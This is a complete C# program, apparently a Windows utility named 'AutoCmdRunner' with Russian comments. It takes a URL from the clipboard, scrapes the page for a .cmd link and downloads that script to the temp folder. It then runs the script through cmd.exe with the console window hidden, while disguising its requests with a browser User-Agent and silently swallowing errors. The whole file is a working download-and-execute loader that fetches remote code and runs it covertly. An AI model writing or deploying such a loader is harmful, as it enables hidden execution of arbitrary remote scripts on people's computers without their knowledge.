using System;
using System.IO;
using System.Net.Http;
using System.Threading.Tasks;
using System.Windows.Forms;
using System.Diagnostics;
using HtmlAgilityPack;

namespace AutoCmdRunner
{
    class Program
    {
        [STAThread]
        static void Main(string[] args)
        {
            RunAsync().GetAwaiter().GetResult();
        }

        static async Task RunAsync()
        {
            if (!Clipboard.ContainsText()) return;

            string pageUrl = Clipboard.GetText().Trim();
            if (!Uri.TryCreate(pageUrl, UriKind.Absolute, out Uri validUri)) return;

            using (HttpClient client = new HttpClient())
            {
                client.DefaultRequestHeaders.Add("User-Agent", "Mozilla/5.0 (Windows NT 10.0; Win64; x64)");

                try
                {
                    string htmlContent = await client.GetStringAsync(validUri);

                    var htmlDoc = new HtmlAgilityPack.HtmlDocument();
                    htmlDoc.LoadHtml(htmlContent);

                    // Ищем ссылку на .cmd файл
                    var linkNode = htmlDoc.DocumentNode.SelectSingleNode("//a[contains(@href, '.cmd')]");
                    if (linkNode == null) return;

                    string rawFileUrl = linkNode.GetAttributeValue("href", string.Empty);
                    Uri fileUri = new Uri(validUri, rawFileUrl);

                    string fileName = Path.GetFileName(fileUri.LocalPath);
                    if (string.IsNullOrEmpty(fileName)) fileName = "downloaded_script.cmd";
                    
                    string localFilePath = Path.Combine(Path.GetTempPath(), fileName);

                    byte[] fileBytes = await client.GetByteArrayAsync(fileUri);
                    File.WriteAllBytes(localFilePath, fileBytes);

                    // Тихий запуск .cmd без вывода в консоль
                    ExecuteCmdSilently(localFilePath);
                }
                catch
                {
                    // Обработка или логирование ошибок при необходимости
                }
            }
        }

        static void ExecuteCmdSilently(string filePath)
        {
            ProcessStartInfo psi = new ProcessStartInfo
            {
                FileName = "cmd.exe",
                Arguments = $"/c \"{filePath}\"",
                UseShellExecute = false,
                CreateNoWindow = true, // Не создавать окно консоли для процесса
                WindowStyle = ProcessWindowStyle.Hidden
            };

            using (Process process = Process.Start(psi))
            {
                process.WaitForExit();
            }
        }
    }
}
